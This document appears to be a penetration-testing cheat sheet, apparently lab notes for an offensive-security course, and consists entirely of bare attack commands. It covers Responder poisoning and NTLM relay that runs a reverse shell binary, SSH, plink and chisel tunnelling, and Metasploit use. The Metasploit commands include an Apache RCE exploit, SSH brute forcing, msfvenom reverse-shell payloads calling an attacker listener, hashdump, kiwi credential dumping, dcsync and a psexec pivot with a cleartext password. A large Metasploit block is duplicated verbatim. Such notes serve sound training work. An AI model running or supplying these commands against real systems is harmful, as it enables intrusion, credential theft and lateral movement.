# Page 1

RESPONDER ATTACK

responder -I eth0 -rdw

SMBRELAY ATTACK

nano /etc/responder/Responder.conf

SMB = Off\
HTTP = Off

responder -I eth0 -rdw\
ntlmrelayx.py -tf smb-relay-list.txt

Other:

ntlmrelayx.py -tf smb-relay-list.txt -smb2support

Interactive:

ntlmrelayx.py -tf smb-relay-list.txt -i\
ntlmrelayx.py -tf smb-relay-list.txt -smb2support -i

Execute binary:

ntlmrelayx.py -tf smb-relay-list.txt -e reverse.exe\
ntlmrelayx.py -tf smb-relay-list.txt -smb2support -e reverse.exe

Command execute:

ntlmrelayx.py -tf smb-relay-list.txt -c 'whoami'\
ntlmrelayx.py -tf smb-relay-list.txt -smb2support -c 'whoami'



### PLINK

plink.exe -l root -pw mysecretpassword 192.168.0.101 -R 8080:127.0.0.1:8080

PC

PLINK.EXE 192.168.1.2 -P 5900 -D 127.0.0.1:9876 -N

### METERPRETER

portfwd add -l 4443 -p 4443 -r 192.168. portfwd add -l 3306 -p 3306 -r 192.168.1.101

PC

meterpreter > ifconfig meterpreter > run autoroute -s 10.127.0.0/24 meterpreter > bg use auxiliary/server/socks\_proxy msf > run -j

### SSH

LOCAL ssh -L 8080:127.0.0.1:8080 admin@10.200.200.113

REMOTE ssh -l root -pw password -R 445:127.0.0.1:445 192.168.1.101

EXTEND ssh -L 8000:INTERNALIP:80 -N admin@10.200.200.113

PC

ssh -NfD 1080 admin@10.200.200.113

### CHISEL

./chisel server -p 10000 -reverse ./chisel client 172.17.0.1:10000 R:3000:127.0.0.1:3000

PC

./chisel server -p 10000 -reverse ./chisel client 192.168.45.192:10000 R:1080:socks



## The Metasploit Framework

### MSFDB

sudo msfdb init sudo systemctl enable postgresql msfconsole -q db\_status workspace -a pen200

### DB\_NMAP

db\_nmap -A 192.168.50.202 hosts services services -p 445 services -p 445 --rhosts vulns creds loot

### MODULES

search type:exploit apache 2.4.49 search type:auxiliary smb use 0 info show options show missing set RHOSTS 192.168.50.202 unset RHOSTS run

### AUXILIARY — SMB

use auxiliary/scanner/smb/smb\_version set RHOSTS 192.168.50.202 run

### AUXILIARY — SSH BRUTE

use auxiliary/scanner/ssh/ssh\_login set USERNAME george set PASS\_FILE /usr/share/wordlists/rockyou.txt set RHOSTS 192.168.50.201 set RPORT 2222 run

### EXPLOIT

use exploit/multi/http/apache\_normalize\_path\_rce set payload linux/x64/shell\_reverse\_tcp set LHOST 192.168.119.2 set RHOSTS 192.168.50.16 set RPORT 80 set SSL false check run

### SESSIONS / JOBS

sessions -l sessions -i 2 sessions -k 2 run -j jobs jobs -k 1

### PAYLOADS

show payloads set payload linux/x64/shell\_reverse\_tcp # non-staged set payload linux/x64/shell/reverse\_tcp # staged set payload linux/x64/meterpreter\_reverse\_tcp

### MSFVENOM

msfvenom -l payloads --platform windows --arch x64 msfvenom -p windows/x64/shell\_reverse\_tcp LHOST=192.168.119.2 LPORT=443 -f exe -o nonstaged.exe msfvenom -p windows/x64/shell/reverse\_tcp LHOST=192.168.119.2 LPORT=443 -f exe -o staged.exe msfvenom -p windows/x64/meterpreter/reverse\_tcp LHOST=192.168.119.4 LPORT=443 -f exe -o met.exe msfvenom -p php/reverse\_php LHOST=192.168.119.2 LPORT=4444 -f raw -o sh.php

### MULTI/HANDLER

use multi/handler set payload windows/x64/shell/reverse\_tcp set LHOST 192.168.119.2 set LPORT 443 run -j

### METERPRETER

sysinfo getuid getpid ps shell channel -l channel -i 1 download /etc/passwd upload /usr/bin/unix-privesc-check /tmp/ lcd /home/kali/Downloads search -f passwords

### POST

idletime getsystem migrate 8052 execute -H -f notepad hashdump

### KIWI

load kiwi creds\_msv creds\_all lsa\_dump\_sam dcsync

### PIVOTING

run autoroute -s 172.16.5.0/24 route add 172.16.5.0/24 12 route print route flush

use post/multi/manage/autoroute set session 12 run

use auxiliary/scanner/portscan/tcp set RHOSTS 172.16.5.200 set PORTS 445,3389 run

### PSEXEC (pivot)

use exploit/windows/smb/psexec set SMBUser luiza set SMBPass "BoccieDearAeroMeow1!" set RHOSTS 172.16.5.200 set payload windows/x64/meterpreter/bind\_tcp set LPORT 8000 run

### SOCKS / PROXYCHAINS

use auxiliary/server/socks\_proxy set SRVHOST 127.0.0.1 set VERSION 5 run -j

## /etc/proxychains4.conf -> socks5 127.0.0.1 1080

sudo proxychains xfreerdp /v:172.16.5.200 /u:luiza

portfwd add -l 3389 -p 3389 -r 172.16.5.200 sudo xfreerdp /v:127.0.0.1 /u:luiza

### RESOURCE SCRIPTS

sudo msfconsole -r listener.rc setg RHOSTS 10.10.10.0/24 unsetg RHOSTS

## listener.rc

use exploit/multi/handler set PAYLOAD windows/meterpreter\_reverse\_https set LHOST 192.168.119.4 set LPORT 443 set AutoRunScript post/windows/manage/migrate set ExitOnSession false run -z -j



### SESSIONS / JOBS

sessions -l sessions -i 2 sessions -k 2 run -j jobs jobs -k 1

### PAYLOADS

show payloads set payload linux/x64/shell\_reverse\_tcp # non-staged set payload linux/x64/shell/reverse\_tcp # staged set payload linux/x64/meterpreter\_reverse\_tcp

### MSFVENOM

msfvenom -l payloads --platform windows --arch x64 msfvenom -p windows/x64/shell\_reverse\_tcp LHOST=192.168.119.2 LPORT=443 -f exe -o nonstaged.exe msfvenom -p windows/x64/shell/reverse\_tcp LHOST=192.168.119.2 LPORT=443 -f exe -o staged.exe msfvenom -p windows/x64/meterpreter/reverse\_tcp LHOST=192.168.119.4 LPORT=443 -f exe -o met.exe msfvenom -p php/reverse\_php LHOST=192.168.119.2 LPORT=4444 -f raw -o sh.php

### MULTI/HANDLER

use multi/handler set payload windows/x64/shell/reverse\_tcp set LHOST 192.168.119.2 set LPORT 443 run -j

### METERPRETER

sysinfo getuid getpid ps shell channel -l channel -i 1 download /etc/passwd upload /usr/bin/unix-privesc-check /tmp/ lcd /home/kali/Downloads search -f passwords

### POST

idletime getsystem migrate 8052 execute -H -f notepad hashdump

### KIWI

load kiwi creds\_msv creds\_all lsa\_dump\_sam dcsync

### PIVOTING

run autoroute -s 172.16.5.0/24 route add 172.16.5.0/24 12 route print route flush

use post/multi/manage/autoroute set session 12 run

use auxiliary/scanner/portscan/tcp set RHOSTS 172.16.5.200 set PORTS 445,3389 run

### PSEXEC (pivot)

use exploit/windows/smb/psexec set SMBUser luiza set SMBPass "BoccieDearAeroMeow1!" set RHOSTS 172.16.5.200 set payload windows/x64/meterpreter/bind\_tcp set LPORT 8000 run

### SOCKS / PROXYCHAINS

use auxiliary/server/socks\_proxy set SRVHOST 127.0.0.1 set VERSION 5 run -j

## /etc/proxychains4.conf -> socks5 127.0.0.1 1080

sudo proxychains xfreerdp /v:172.16.5.200 /u:luiza

portfwd add -l 3389 -p 3389 -r 172.16.5.200 sudo xfreerdp /v:127.0.0.1 /u:luiza

### RESOURCE SCRIPTS

sudo msfconsole -r listener.rc setg RHOSTS 10.10.10.0/24 unsetg RHOSTS

## listener.rc

use exploit/multi/handler set PAYLOAD windows/meterpreter\_reverse\_https set LHOST 192.168.119.4 set LPORT 443 set AutoRunScript post/windows/manage/migrate set ExitOnSession false run -z -j
